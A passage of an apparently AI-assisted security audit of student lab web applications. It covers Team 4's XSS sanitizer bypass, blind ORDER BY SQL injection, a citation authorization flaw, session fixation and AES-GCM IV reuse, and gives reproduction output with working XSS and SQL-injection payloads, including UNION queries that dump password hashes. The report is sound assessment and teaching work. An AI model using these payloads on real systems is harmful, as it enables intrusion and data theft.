- `.../sanitizer/SecurityPolicyVisitor.java:19-21,42-62` — `title` allow-listed, unvalidated; `isSafeUrl` at `:65-68`.
- `.../sanitizer/SanitizerPipeline.java:23-28` — policy runs before macro expansion.
- `.../sanitizer/MathMacroExpander.java:41-44` — `data-label` written post-policy.
- `Team 4/src/main/resources/templates/note-detail.html:37` — `th:utext="${note.sanitizedHtml}"` (the sink).
- `.../service/NoteService.java:78,123` and `.../service/BackupRestoreService.java:147` — the three places `sanitize()` output is persisted.
- `.../config/SecurityConfig.java:31-33` — the CSP.

**Evidence (CONFIRMED-REPRO).** The pipeline was ported line-by-line to JavaScript (tokenizer regex,
allow-lists, `isSafeUrl`, macro regex, both escapers) and driven with payloads **and negative controls** —
see [§5.6](#56-team-4--sanitizer-pipeline-port). All three vectors produce live event handlers while the
obvious payloads are correctly stripped:

```
IN : <p title="&quot; onmouseover=&quot;alert(document.domain)">hover me</p>
OUT: <p title="" onmouseover="alert(document.domain)">hover me</p>                       <- XSS

IN : [[formula:E=mc2|&quot; onmouseover=&quot;alert(document.domain)]]
OUT: <span class="vault-formula" data-label="" onmouseover="alert(document.domain)">E=mc2</span>   <- XSS

IN : <a href="https://x&quot; onfocus=&quot;alert(1)&quot; autofocus=&quot;">link</a>
OUT: <a href="https://x" onfocus="alert(1)" autofocus="">link</a>                         <- XSS

IN : <p class="x" onmouseover="alert(1)">control</p>   OUT: <p class="x">control</p>      <- stripped
IN : <script>alert(1)</script>                         OUT: (empty)                       <- stripped
IN : <img src=x onerror=alert(1)>                      OUT: (empty)                       <- stripped
```

(The controls matter: they show the allow-list and the `on*` prefix check do work, and that the defect is
specifically the serializer plus the two post-policy gaps.)

**Impact.** Full action-as-victim inside the vault: read every note the victim can see (the note body is
in the DOM), change or delete notes they can write, add shares, and read the audit log. Spring Security's
CSRF token is present in the page's forms and is readable by same-origin script, so CSRF protection does
not contain the payload.

**Prerequisites.** An account and one note shared with the victim — core functionality. The `title` vector
needs no macro and no link, so it is the cleanest to script.

**Safe validation.** Create a note whose content is the `title` payload with the handler replaced by a
same-origin, non-destructive marker (e.g. `onmouseover="document.title='xss'"`), share it with a second
lab account, open it in a browser and confirm the handler is in the DOM and fires. Lab accounts only.

**Remediation.** Make `escapeHtmlAttribute` actually escape (`&`, `<`, `>`, `"`, `'`), reusing
`escapeHtmlText`. Validate **every** allow-listed attribute, `title` included, against a character
allow-list. Run `enforcePolicy` *after* `expandMacros` (or validate attributes the expander adds).
Re-check `href` on the exact string that will be emitted. Then replace the whole hand-written pipeline
with OWASP Java HTML Sanitizer — a four-stage custom parser plus serializer is not a defensible place to
put this control.

**Status:** CONFIRMED-REPRO (bypass proven against a faithful port; browser execution NEEDS-LIVE).
*Likely intent: intended (Injection).*

---

#### T4-02 — Blind SQL injection in the relevance `ORDER BY`

**Description.** `SimilarityExpressionNormalizer` builds the `ORDER BY` fragment by concatenation:

```java
// SimilarityExpressionNormalizer.java:33-37
String relevanceExpression =
    "CASE WHEN LOWER(n.title) LIKE '%" + resolvedAnchor + "%' THEN " + RELEVANCE_BOOST_EXPRESSION
  + " ELSE n.relevance_score_base END";
```

`resolvedAnchor` is the similarity anchor parsed out of the dashboard's `q` parameter — `sort
similarity("<anchor>")`. Two things make the quote reachable: the lexer copies everything except `"`
verbatim inside a quoted string literal (so a raw `'` passes), and `resolveEscapes` decodes `\uXXXX`
sequences (so `'` also yields `'`). The fragment is appended to the statement in
`SqlDialectCompiler.executeNoteIdSearch` and executed.

**Severity: High.** An authenticated user can evaluate arbitrary SQL expressions against the database and
read data from any table one bit at a time. The database role is the PostgreSQL bootstrap superuser
(`POSTGRES_USER` in the official image), so `pg_read_file()` and other superuser functions are also
available through the same oracle.

**Location.**
- `.../engine/query/SimilarityExpressionNormalizer.java:34` — the concatenation; `:45-64` — `resolveEscapes`.
- `.../engine/query/SqlDialectCompiler.java:58-67` — `sql.append(" ORDER BY ").append(sortFragment.orderBySql())` then `jdbcTemplate.query`.
- `.../engine/query/SearchQueryLexer.java:36-60` — the string-literal path that preserves `'` and `\uXXXX`.
- `.../engine/query/FilterAstParser.java:36-57,80-82,87-102` — how `sort similarity(anchor)` reaches the normalizer.
- `.../controller/web/VaultWebController.java:58-76` — `GET /dashboard?q=&sort=`.
- `.../service/NoteService.java:180-201` — caller.

**Evidence (CONFIRMED-CODE).** The injection point is a literal string concatenation into a `LIKE`
pattern, and the surrounding code is parameterised (`?` for owner id and all predicates), which confirms
the author knew the pattern and made an exception here. The exact channel matters for the exploit, so both
the available and the unavailable channels were determined:

- **Available — result ordering.** The statement returns `SELECT n.id` and the controller renders the
  notes in that order. Injecting `CASE WHEN (<predicate>) THEN n.id ELSE -n.id END` flips the order of the
  attacker's own notes on the dashboard: a clean one-bit oracle per request, visible in the HTML.
- **Available — timing.** `RELEVANCE_BOOST_EXPRESSION`
  (`SimilarityExpressionNormalizer.java:13-15`) is a deliberately expensive
  `SELECT COUNT(*) FROM generate_series(1, 90000) … MD5(…)`. Making that subexpression conditional on the
  predicate gives a large, reliable timing difference.
- **Not available — UNION exfiltration.** `NoteService.searchOwnedNotes` intersects the returned ids with
  `findAllByOwnerIdOrderByPinnedDescUpdatedAtDesc(ownerUserId)` via a `byId` map
  (`NoteService.java:188-199`), so foreign ids are silently dropped and never rendered.
- **Not available — stacked statements.** `jdbcTemplate.query(sql, rowMapper, args)` uses a
  `PreparedStatement`, and the PostgreSQL JDBC driver rejects multiple commands in one prepared
  statement. No `; DROP`, no `COPY … FROM PROGRAM`, so no RCE on the database host.
- **Not available — error-based extraction.** `application.yml:3-7` sets `include-message: never`,
  `include-stacktrace: never`; `GlobalExceptionHandler` only reflects `SecurityException` and
  `IllegalArgumentException` messages, not JDBC errors.

**Impact.** Read any table: other users' `notes.raw_content` and `title`, `user_account` rows,
`note_share` rows, `audit_log_entry`. With superuser privileges, `pg_read_file('/etc/passwd')` and similar
are readable through the same oracle. Blind, so slow, but unbounded.

**Prerequisites.** Any authenticated account and at least two own notes so an ordering change is visible.

**Safe validation.** `GET /dashboard?q=sort similarity("x' OR 'a'='a")` and compare the rendered note
order against `sort similarity("x")`; then a single `CASE WHEN` probe with a predicate whose answer you
already know (e.g. `(SELECT count(*) FROM user_account) > 0`). Read-only expressions only.

**Remediation.** Pass the anchor as a bind parameter: build `CASE WHEN LOWER(n.title) LIKE ? THEN …` and
add `"%" + anchor + "%"` to `boundOrderParameters` — the `NormalizedSortFragment` record already carries a
parameter list for exactly this, and it is returned empty. Delete `resolveEscapes`.

**Status:** CONFIRMED-CODE. *Likely intent: intended (Injection).*

---

#### T4-03 — Citation transitivity grants read access to another user's note

**Description.** `ShareTransitivityResolver.resolveReferencedNoteMask` ORs in a permission mask from the
**wrong direction** of the share graph:

```java
// ShareTransitivityResolver.java:30-33
if (citationContext && requesterAuthoredSource
        && edge.grantsDirectedAccess(sourceNote.getId(), requestingUserId, targetOwnerId)) {
    resolvedMask |= edge.permissionMask();
}
```

The edge being matched is "*I* granted access to *my* source note to the target note's owner". That is a
grant the attacker made themselves, and it is treated as evidence that the attacker may read the target
note. Every `CITATION` reference takes this branch.

**Severity: High.** Cross-user confidentiality break: the attacker reads a note that was never shared with
them, by granting a share of their own.

**Location.**
- `.../engine/acl/ShareTransitivityResolver.java:22-34`.
- `.../engine/acl/PermissionGraphEvaluator.java:57-72` — `canReadReferencedTarget`.
- `.../service/NoteService.java:204-230` — `addCitationReference` (the gate on line 226 uses the broken resolver).
- `.../service/NoteService.java:232-249` — `getAuthorizedReferencedNotes`.
- `Team 4/src/main/resources/templates/note-detail.html:80-86` — the "Linked Notes" block renders
  `refNote.title`, `refNote.classification` and `refNote.rawContent`.

**Evidence (CONFIRMED-CODE).** Attack sequence, with every guard checked:

1. Attacker owns note **S**; victim owns private note **T**.
2. Attacker shares **S** with the victim (`POST /notes/S/shares`, any permission). This creates the edge
   `(noteId=S, grantor=attacker, grantee=victim)` and is a legitimate action — `shareNoteWithUser` only
   requires `isOwner(attacker, S)`.
3. Attacker posts `POST /notes/S/references` with `targetNoteUuid = T`. `addCitationReference` requires
   `canWrite(attacker, S)` → true (owner). It then builds the reference with context `"CITATION"` and
   calls `canReadReferencedTarget`, which hits the branch above: `citationContext` true,
   `requesterAuthoredSource` true, and the edge from step 2 matches → mask includes `PERM_READ` → the
   gate passes.
4. `GET /notes/S` → `getAuthorizedReferencedNotes` re-evaluates the same predicate, still true, and the
   template renders **T**'s title, classification and `rawContent`.

**Impact.** Disclosure of the title, classification and full body of the targeted note. Read-only — the
mask does not reach `PERM_WRITE` unless the attacker granted `WRITE` on their own note, in which case
`resolvedMask` becomes `3`; the only sink that consumes it is `canReadReferencedTarget`, which checks
`PERM_READ`, so there is no write primitive here.

**Prerequisites — state this honestly.** The attacker needs the victim's **note UUID**. These are
`UUID.randomUUID()` values (`NoteService.java:86`), not enumerable, and the UI exposes a
"Link Another Note (Note ID)" paste field for exactly this handle. Realistic sources: a note the victim
once shared (whose UUID appears in the URL) and whose share was later revoked; a UUID pasted into a
shared note, a chat or a ticket; or a URL in a browser history/log. `addCitationReference` is also a
*presence oracle* — `GlobalExceptionHandler` reflects `"Target note not found"` versus
`"Cannot create citation reference to an unauthorized target note"` — but a 122-bit random UUID is not
brute-forceable, so that does not remove the precondition.

**Safe validation.** Two lab accounts, both yours. B creates note T and gives you its UUID out of band
(simulating a leaked identifier). A shares note S with B, posts the citation, and loads `/notes/S` to see
T's content. Then delete the reference.

**Remediation.** Delete the entire `citationContext && requesterAuthoredSource` branch — it has no sound
reading. Access to a citation target must depend only on edges that grant the **requester** access to the
**target**, i.e. the first condition on line 27. Add a regression test asserting that sharing your own
note never grants you access to anything.

**Status:** CONFIRMED-CODE. *Likely intent: intended (Authorization).*

---

#### T4-04 — Session fixation protection explicitly disabled

**Description.** `SecurityConfig` turns off the session-id rotation that Spring Security performs on
authentication:

```java
.sessionManagement(session -> session.sessionFixation().none())   // SecurityConfig.java:38
```

The session id established before login survives the OIDC authentication, so an id known to an attacker
becomes an authenticated session.

**Severity: Medium** in general, **High in the deployment the assignment specifies.** Full session hijack
(complete account takeover) once the attacker can plant a known session id in the victim's browser.

**Location.** `Team 4/src/main/java/be/kuleuven/rsbd/vault/config/SecurityConfig.java:38`;
`Team 4/src/main/resources/application.yml:8-15` (cookie `CIPHERVAULT_SID`, `same-site: lax`,
`secure: false`).

**Evidence (CONFIRMED-CODE).** Spring Security's default is
`sessionFixation().migrateSession()`; `.none()` is an explicit opt-out. Tomcat only honours a client-sent
id if a matching session exists server-side, which the attacker satisfies by fetching `/login` first to
have one created for them.

**Impact and why the lab topology matters.** The attacker (1) visits the app and records their own
`CIPHERVAULT_SID`, (2) plants that value in the victim's browser, (3) waits for the victim to log in via
Keycloak, (4) replays the cookie and is authenticated as the victim. Step (2) normally needs XSS or a
network position, and here there is a cheaper route: §7.1 gives every team a sibling host under
`rsbd.securitybydesign.top`, and a cookie written from `teamNN.rsbd.securitybydesign.top` with
`Domain=.rsbd.securitybydesign.top; Path=/` is sent to `team04` as well. Cookie tossing from a host the
attacking team controls is therefore available without any flaw in Team 4's own code. `secure: false`
additionally allows a plain-HTTP network attacker to set it.

**Prerequisites.** Control of any `*.rsbd.securitybydesign.top` host (every team has one), or XSS
(T4-01 provides it), or a network position; plus the victim logging in afterwards.

**Safe validation.** Lab only, two browser profiles. Profile A notes its `CIPHERVAULT_SID`; set the same
value in profile B via devtools (equivalent to the tossed cookie); log in as the victim lab account in B;
reload A and confirm it is authenticated. No third-party hosts.

**Remediation.** Remove the line (the default `changeSessionId()`/`migrateSession()` is correct), set
`server.servlet.session.cookie.secure: true` with `same-site: strict`, serve only over HTTPS with HSTS
including subdomains, and prefer a `__Host-` cookie name so sibling hosts cannot write it.

**Status:** CONFIRMED-CODE. *Likely intent: intended (Authentication) — v1 noted this but judged the
precondition hard; in this specific lab it is not.*

---

#### T4-05 — Backup manifest and payload frames share one AES-GCM key **and** IV

**Description.** The archive contains two AES-256-GCM frames encrypted with the same `containerKey`:

```java
int manifestChunkIndex = keyRatchet.beginSection(SECTION_MANIFEST);   // always 0
byte[] manifestIv = ivGenerator.nextFrameIv(salt, SECTION_MANIFEST, manifestChunkIndex);
int payloadChunkIndex  = keyRatchet.beginSection(SECTION_PAYLOAD);    // always 0
byte[] payloadIv  = ivGenerator.nextFrameIv(salt, SECTION_PAYLOAD,  payloadChunkIndex);
```

`beginSection` returns the constant `SECTION_START_INDEX = 0` for every section, and `nextFrameIv`
**never reads its `sectionName` parameter** — the IV is `SHA-256(salt ⊕ index)[0..12]`. Both IVs are
therefore byte-identical, under one key. The names (`HkdfKeyRatchet`, `nextFrameIv`,
`DeterministicIvGenerator`) promise a ratchet that does not exist.

**Severity: High.** The archive is the application's "HIGH_ASSURANCE" protected backup (its own banner
string says so). An attacker holding the file recovers plaintext from it without the passphrase.

**Location.**
- `.../engine/crypto/BackupArchiveSerializer.java:58-66` (and `:87-91` on the decrypt side).
- `.../engine/crypto/HkdfKeyRatchet.java:22,76-79` — `beginSection` returns a constant.
- `.../engine/crypto/DeterministicIvGenerator.java:19-30` — `sectionName` unused.
- `.../engine/crypto/HkdfKeyRatchet.java:55-74` — `deriveContainerKey` has no section input either.
- `.../service/BackupRestoreService.java:94-112` — what goes into each frame.

**Evidence (CONFIRMED-CODE).** `nextFrameIv`'s body references only `containerSalt` and `chunkIndex`;
`sectionName` appears solely in the signature. With both indices 0 and one key, the two frames form a
textbook two-time pad: `C_manifest ⊕ C_payload = P_manifest ⊕ P_payload` over the shorter length. The AAD
does differ per section (`GcmFrameCipher.buildAad`), which separates the **tags** but has no effect on the
keystream.

The manifest is almost entirely known plaintext, which is what makes this immediately exploitable:
`DiagnosticManifestSection` is `{formatIdentifier:"CVBK-1.0", exporterUsername, vaultUuid, noteCount,
attachmentCount, schemaPolicyBanner:"CIPHERVAULT-BACKUP-SPEC-1.0;CIPHER=AES-256-GCM;KDF=PBKDF2-HMAC-SHA256-600000;MODE=HIGH_ASSURANCE"}`
— two constants from `BackupRestoreService.java:30-31,96`, and `vaultUuid` is stored **in cleartext in the
container header** (`BackupContainerHeader.writeTo`). Only `exporterUsername` and the two small integers
are unknown, and both are short and guessable. So the keystream is recoverable for the full manifest
length, which decrypts the first ~250–350 bytes of the payload JSON — i.e. the first note's `noteUuid`,
`title` and the start of its `rawContent`.

**Impact.** Partial-to-substantial plaintext recovery from a passphrase-protected vault export with no
passphrase and no key. The same key/IV collision also yields the GHASH subkey `H` and `E_K(J0)`
("forbidden attack"), which permits forging a valid frame for any ciphertext whose keystream is known —
i.e. an archive that the victim's own passphrase accepts, injecting attacker-chosen notes on restore. The
confidentiality leg is a direct consequence of the code; treat the forgery leg as sound in theory and
**unvalidated** in this pass.

**Prerequisites.** One `.vaultbak` file. No credentials.

**Safe validation.** Export a lab vault, parse the two frames per `writeFrame`'s format
(`int seq | byte ivLen | iv | int ctLen | ct`), assert the two IVs are equal, XOR the ciphertexts, and
reconstruct the manifest from the two known constants plus the cleartext `vaultUuid` to recover payload
bytes. Fully offline, own data.

**Remediation.** Make the IV unique per frame: either a random 12-byte IV per frame (it is already stored
in the frame, so nothing else must change) or bind the section into the derivation —
`HKDF(masterKey, salt, sectionName)` for the key *and* include `sectionName` in `nextFrameIv`. Make
`beginSection` maintain real per-section state. Add a test asserting that no two frames in one archive
share an (key, IV) pair. The PBKDF2 work factor (600 000) and the random per-export salt are fine and
should be kept.

**Status:** CONFIRMED-CODE. *Likely intent: intended (Cryptography).*

---

#### T4-06 — Blob dedup reference counting desynchronises on import → destroys another user's attachment

**Description.** Uploads store attachment bytes content-addressably at `shared/<sha256>.blob` and maintain
a `BlobReference.refCount`. The restore path reuses an existing blob key but **never increments** the
reference count:

```java
// BackupRestoreService.java:201-210
Optional<String> existingOwnerBlobKey = deduplicationIndex.resolveExistingOwnerStorageKey(
        ownerUserId, attRecord.sha256Checksum(), attRecord.storageReferenceKey());
if (existingOwnerBlobKey.isPresent() && attRecord.fileData() != null) {
    storageKey = existingOwnerBlobKey.get();      // may be "shared/<sha>.blob"
    ...                                            // no blobReferenceRepository update
}
```

`deleteAttachment` decrements for every attachment row whose key starts with `shared/` and deletes the
physical blob at zero. Because the blob namespace is **global** (keyed on content hash, not on owner), the
count can be driven to zero while other users' attachment rows still point at the file.

**Severity: Medium.** Cross-user destruction of attachment data (integrity and availability), with a
precondition that the attacker possesses the same bytes as the victim.

**Location.**
- `.../service/BackupRestoreService.java:201-219`.
- `.../service/AttachmentService.java:67-80` — upload creates/increments `BlobReference`.
- `.../service/AttachmentService.java:133-152` — delete decrements and unlinks at zero.
- `.../engine/storage/VaultBlobStorageEngine.java:54-56` — `sharedStorageKey` is `shared/<sha256>.blob`, owner-independent.
- `.../engine/storage/BlobDeduplicationIndex.java:21-30` — lookup scoped to the importer's own attachments.

**Evidence (CONFIRMED-CODE).** Sequence: the victim uploads file **F** → `shared/<sha>` with
`refCount = 1`. The attacker uploads the same **F** → `refCount = 2`. The attacker then imports a backup
containing *n* attachment records with `sha256Checksum = <sha>` → *n* extra rows on the same shared key,
`refCount` still 2. The attacker deletes their own *n + 1* attachments → `refCount` reaches 0 → the
physical blob is unlinked → the **victim's** attachment download now fails
(`VaultBlobStorageEngine.readBlob` throws `IOException("Attachment blob not found")`). The victim's note
and metadata survive; the file content is gone.

**Impact.** Permanent loss of another user's attachment content. The lookup is scoped by `ownerId`, so
there is **no** cross-user *read* here — the attacker can only target bytes they already have. Also, in
the reuse branch `checksum` is recomputed from `fileData` while `storageKey` still points at the old blob,
so an attachment row can advertise a checksum that does not match the bytes served (integrity of the
dedup index).

**Prerequisites.** An account, and possession of bytes identical to the victim's attachment — e.g. a file
the attacker previously sent to the victim, a logo, a shared PDF, or any file whose hash they can obtain
and reproduce.

**Safe validation.** Two lab accounts and a file you created. Upload it from both, import a crafted
archive from the attacker account, delete the attacker's attachments, and show the victim's download now
500s. Only your own test file.

**Remediation.** On reuse, increment the `BlobReference` inside the same transaction (and create one if
absent); better, make reference counting the single code path for acquiring a blob key. Give shared blobs
a real reference table keyed on `(storage_key, attachment_id)` rather than a counter, or scope the
content-addressed namespace per owner so one tenant can never affect another's bytes. Keep the recomputed
checksum consistent with the stored key.

**Status:** CONFIRMED-CODE. *Likely intent: unclear — v1 read this as reference-counting sloppiness; the
cross-user consequence comes from the global `shared/` namespace and is worth demonstrating because it may
well survive into the hardened build.*

---

#### Team 4 — verified non-issues

| Candidate | Why it does not hold |
|---|---|
| Path traversal in attachment storage | `AttachmentPathResolver.resolveForOwner` requires the key to start with `user_<ownerId>/`, then `normalize()`s and checks `startsWith(userDir)` **and** `startsWith(storageRoot)`; `resolveShared` does the same against `shared/`. Both fail closed. `ArchiveManifestValidator.validateStorageReferenceKey` additionally rejects `..`, leading separators and `:`. |
| Filename-based traversal or header injection | `sanitizeDisplayFilename` NFKC-normalises, takes the segment after the last `/` or `\`, and replaces everything outside `[a-zA-Z0-9._\- ]` with `_`; downloads use Spring's `ContentDisposition` builder with UTF-8 encoding. |
| SQL injection anywhere else | Every repository method uses JPQL with named parameters (`@Query` + `:param`); `SqlDialectCompiler` binds `?` for the owner id and all predicates. The `ORDER BY` fragment is the only concatenation. |
| CSRF | `SecurityConfig` never calls `.csrf(...)`, so Spring Security's default protection stays enabled, and all Thymeleaf forms use `th:action`, which injects `_csrf`. Protected. |
| OIDC issuer/expiry validation | `OidcSessionBridge.synchronizeOidcIdentity` checks the issuer against the configured value and rejects expired ID tokens; PKCE (S256) is enabled via `OAuth2AuthorizationRequestCustomizers.withPkce()`; identity is keyed on `oidcSubject`, with username/e-mail collisions resolved by suffixing rather than rebinding. Correct. |
| Note/share/attachment authorization in general | `PermissionGraphEvaluator` resolves owner → `PERM_OWNER`, direct share → its bitmask, otherwise `PERM_NONE`, and every service entry point checks it (`getAuthorizedNote`, `updateNote`, `deleteNote`, `uploadAttachment`, `downloadAttachment`, `deleteAttachment`, `shareNoteWithUser`, `revokeShare`, `listSharesForNote`). The citation branch (T4-03) is the one hole. |
| Cross-user note overwrite via backup import | `findByNoteUuidAndOwnerId(record.noteUuid(), ownerUserId)` is scoped to the importer, so an archive cannot overwrite someone else's note. |
| Audit-log disclosure | `getRecentAuditLogs(username)` filters on the actor's own username. No cross-user leak. |
| XSS via `rawContent` elsewhere | Only `note-detail.html:37` uses `th:utext`; every other binding (`th:text`, including the Linked Notes block and the edit textarea) is escaped. |
| Stacked queries / RCE through T4-02 | PgJDBC `PreparedStatement` rejects multiple commands — see T4-02. |

---

## 4. Cross-cutting observations

1. **Every team's backup feature is the weakest component.** Four different designs, four crypto defects:
   unauthenticated CBC under a shared static key (T1-05), one GCM nonce for all items (T2-03), a key
   derivation that cannot produce a valid key at all plus a plaintext fallback (T3-05), and one
   key+IV for two frames (T4-05). Two of them (T2, T4) have strong KDFs and careful AAD construction and
   are still broken by nonce/IV management — worth one slide in the presentation.
2. **"Sanitiser" and "guard" functions concentrate the defects.** T1-01, T1-02, T2-01, T4-01 and T4-02 are
   all cases where a function exists, is named as if it enforces a boundary, and does not: a quote decoder
   called from a renderer, a wildcard escaper used as a SQL escaper, a keyword blocklist used as a
   parameteriser, an entity decoder named `escapeHtmlAttribute`. Reading what the function *does* rather
   than what it is called found most of this report.
3. **Ordering of pipeline stages is a security property.** Team 4's macro expander runs after the policy
   pass, so everything it adds is unvalidated. Team 1's `on*` filter runs after the `<img>` has been
   assembled, so it is a string rewrite over already-generated markup.
4. **Authorization expressed as a comparison on one derived value is fragile.** Team 2's
   `access === 'read'` and Team 1's `role === … || flag` both fail by admitting a value the author did not
   enumerate. Team 4's bitmask evaluator is the better design and holds everywhere except the one branch
   that reasons about the wrong edge direction.
5. **The shared `*.rsbd.securitybydesign.top` domain weakens every SameSite and cookie assumption.**
   It is what makes T3-04 (CSRF) and T4-04 (session fixation via cookie tossing) practically exploitable
   rather than theoretical. Make this explicit in the report — it is a lab-topology fact graders can check.

---

## 5. Reproduction evidence

All commands below were run locally. No application instance was contacted. Scripts live in
`/tmp/claude-1000/-home-hmz-hunt/e705d0d5-50ec-4c6c-99f7-907a7e27d86c/scratchpad/` for this session and
should be re-created inside the deliverable `exploits/` tree (see `requirements.md`).

### 5.1 Team 1 — `renderContent` and prototype pollution

Imports the team's own `Team 1/src/security.js`; `merge`/`prefsPayloadAllowed` copied verbatim from
`Team 1/src/server.js:42-65`.

```
"![a](x\" onerror=\"alert(1))"  => <img src="x" data-onerror="alert(1" alt="a">
"![a](x\"/onerror=\"alert(1))"  => <img src="x"/onerror="alert(1" alt="a">
"<img src=x onerror=alert(1)>"  => &lt;img src=x data-onerror=alert(1)&gt;

own __proto__ prop present: true
prefsPayloadAllowed: true
before: canEdit('viewer')= false  canManage('viewer')= false
after : canEdit('viewer')= true   canManage('viewer')= true
Object.prototype.collaborativeSharing = true
JSON.stringify(candidate) = {}
```

Arbitrary-JS payload (parentheses written as JS `\u` escapes because `)` terminates the markdown URL):

```
stored  : ![a](x"/onerror="location='javascript:alert(1)')
rendered: <img src="x"/onerror="location='javascript:alert(1)'" alt="a">
```

### 5.2 Team 1 — `sortGuard` bypass and the `ORDER BY` oracle

Guard copied verbatim from `Team 1/src/server.js:86,88`; SQL run on Python `sqlite3` with the schema from
`Team 1/src/db.js`.

```
ALLOWED   updated_at
ALLOWED   1 LIMIT 1+(SELECT count(*) FROM users WHERE email > 'm')
ALLOWED   (SELECT content FROM notes WHERE owner_id<>'x' LIMIT 1)
ALLOWED   1 LIMIT (SELECT count(*) FROM notes n2 WHERE n2.content > 'a')
BLOCKED   title; DROP TABLE notes
BLOCKED   1 UNION SELECT 1

(rows, payload_chars) <= injected ORDER BY
(2, 10) <= updated_at
(2, 10) <= 1 LIMIT 1+(SELECT count(*) FROM notes n2 WHERE n2.owner_id<>'me' AND n2.content > 'T')
(1,  4) <= 1 LIMIT 1+(SELECT count(*) FROM notes n2 WHERE n2.owner_id<>'me' AND n2.content > 'U')
(1,  4) <= 1 LIMIT (SELECT count(*) FROM users WHERE email > 'm')
```

### 5.3 Team 2 — help-search injection and GCM nonce reuse

Escaper from `help/repository.ts:16-18`; see the rendered statement in T2-01. Payload constraint check:

```
probe: ' or 'a'='a                      (11 chars, contains _ % \ : false)
dump : ' union all select n.a,u.username,n.title,n.body,now() from notes n(a,owner,title,body,e,f)
        join users u on u.id=n.owner where 'x'='x        (133 chars, contains _ % \ : false)
```

Nonce reuse, re-implementing `sealBackup` with `node:crypto` (single nonce, per-item AAD, as in
`backup/crypto.ts:107-126`):

```
recovered plaintext of item 1 (first 24 bytes): "{\"kind\":\"note\",\"title\":\""
P1 xor P2 (full overlap) matches: true
item1 plaintext recovered from P1^P2 and known P2:
  "{\"kind\":\"note\",\"title\":\"Bank\",\"content\":\"IBAN BE71 0961 2345 6769 pin 4471\",…"
```

### 5.4 Team 3 — search SQL injection on SQLite

Statement built exactly as `notes/views.py:246`; schema uses the real table names.

```
1) empty q, no auth, no owner filter -> [(1,'alice private','IBAN BE71 secret'),(2,'bob private','bob diary')]
2) ' UNION SELECT id, username, password FROM auth_user --
   -> [(1,'alice','pbkdf2_sha256$1000000$abc$HASH1'),(1,'alice private','IBAN BE71 secret'),
       (2,'bob','pbkdf2_sha256$1000000$def$HASH2'),(2,'bob private','bob diary')]
3) ' UNION SELECT 1, name, sql FROM sqlite_master --
   -> [(1,'auth_user','CREATE TABLE auth_user(...)'),(1,'notes_notes','CREATE TABLE notes_notes(...)'),…]
4) ' UNION SELECT 1, '<svg onload=alert(1)>', 'x' --
   -> [(1,'<svg onload=alert(1)>','x'), …]        (then concatenated into the HTML response)
```

### 5.5 Team 3 — MD5/Fernet key and the `DEBUG` coercion

```
md5 digest len: 16 | key[:32] len: 16 | b64 key: b'nMKuihunqT2jm0b8EBnEgQ==' len: 24
Fernet rejected -> ValueError Fernet key must be 32 url-safe base64-encoded bytes.

DEBUG=''       -> bool() = False
DEBUG='False'  -> bool() = True
DEBUG='0'      -> bool() = True
DEBUG='false'  -> bool() = True
DEBUG='1'      -> bool() = True
```

### 5.6 Team 4 — sanitizer pipeline port

Line-by-line JavaScript port of `HtmlTokenStream`, `AstTreeBuilder`, `SecurityPolicyVisitor`,
`MathMacroExpander` and `CanonicalHtmlSerializer`, including the `ATTR_PATTERN` regex, both allow-lists,
`isSafeUrl`, the macro regex and both escape functions.

```
IN : <p title="&quot; onmouseover=&quot;alert(document.domain)">hover me</p>
OUT: <p title="" onmouseover="alert(document.domain)">hover me</p>

IN : [[formula:E=mc2|&quot; onmouseover=&quot;alert(document.domain)]]
OUT: <span class="vault-formula" data-label="" onmouseover="alert(document.domain)">E=mc2</span>

IN : <a href="https://x&quot; onfocus=&quot;alert(1)&quot; autofocus=&quot;">link</a>
OUT: <a href="https://x" onfocus="alert(1)" autofocus="">link</a>

IN : <p class="x" onmouseover="alert(1)">plain event handler (control)</p>
OUT: <p class="x">plain event handler (control)</p>
IN : <script>alert(1)</script>                 OUT: (empty)
IN : <img src=x onerror=alert(1)>              OUT: (empty)
```

---

## 6. Corrections to v1

| v1 claim | v2 verdict |
|---|---|
| Team 3: "SQL injection in search" at `notes/views.py:246` **and** `:249` | **Confirmed at 246/249** (the `search` view) — and strengthened: the view is also unauthenticated, has no owner filter, and returns DB errors verbatim. |
| Team 3: "SQL injection … `:262`" listed under the same finding as `raw_view` | **REFUTED.** `path('raw/<int:pk>/')` restricts `pk` to digits, so the `%`-formatted statement is not injectable. The **authorization** and **XSS** defects at `:262,268` are real (T3-03). |
| Team 3: "`DEBUG=False` is a non-empty string and becomes `True`" | **Confirmed for the README's documented value**, but incomplete: the shipped `mysite/.env` contains `DEBUG=` (empty) → `False`, and `load_dotenv(override=True)` makes the file win over `docker run --env-file`. Because `static()` returns `[]` unless `DEBUG`, the media findings are *conditional* and the attachment feature does not work at all when `DEBUG` is false. v2 states the dependency and tells the exploit to record the observed value (T3-06, T3-08). |
| Team 3: missing central CSRF check — "practical impact depends on when the browser sends the session cookie" | **Confirmed and resolved.** SameSite=Lax does not protect here, because every team shares the registrable domain `rsbd.securitybydesign.top` and SameSite ignores subdomain and port. Fully exploitable in the documented deployment (T3-04). |
| Team 3: broken key derivation for encrypted backups | **Confirmed and proven** — `Fernet` raises `ValueError` on the 24-character key, so the password-protected export returns HTTP 500 and the plaintext branch is the only working export. Added: unsalted MD5 is also a weak KDF, and import performs no integrity check (T3-05). |
| Team 1: "SQL injection in backup export … inserted directly as SQL" | **Confirmed**, with the missing operational detail: `sortGuard` blocks `union`/`substr`/`--`/`;` so the channel is a *blind* one; v2 supplies a bypass that the guard allows and a concrete oracle (response length) with measured results (T1-02). |
| Team 1: "stored XSS … the markdown renderer makes quotes active again, so note content can influence HTML attributes" | **Confirmed and completed.** v1 stopped at "can influence attributes"; the `on*` filter actually blocks the obvious payload. v2 gives the `/`-separator bypass and a parenthesis-free arbitrary-JS payload, both verified on the shipped code (T1-01). |
| Team 1: "login CSRF … nonce check is also off" | **Confirmed**, with the exact mechanism: `consumeLoginAttempt` is declared with two parameters and called with three, so the browser id is discarded (T1-04). |
| Team 1: "prototype pollution with role bypass … *can* modify a shared prototype" | **Confirmed and proven**, including that `prefsPayloadAllowed` does not stop it. v2 also bounds the impact (viewer → editor/manager on notes already shared with the attacker; it does **not** reach unshared notes) and records the EJS-RCE escalation as unverified (T1-03). |
| Team 1: "backup encryption without integrity check … import cannot cryptographically distinguish modified ciphertext" | **Confirmed as a weakness**, but v2 adds the missing impact analysis and two explicit refutations: re-targeting another user's backup is **not** possible (the `owner` field spans three blocks and CBC garbling destroys the JSON), and there is **no padding oracle** (all failures return an identical 400 body) (T1-05). |
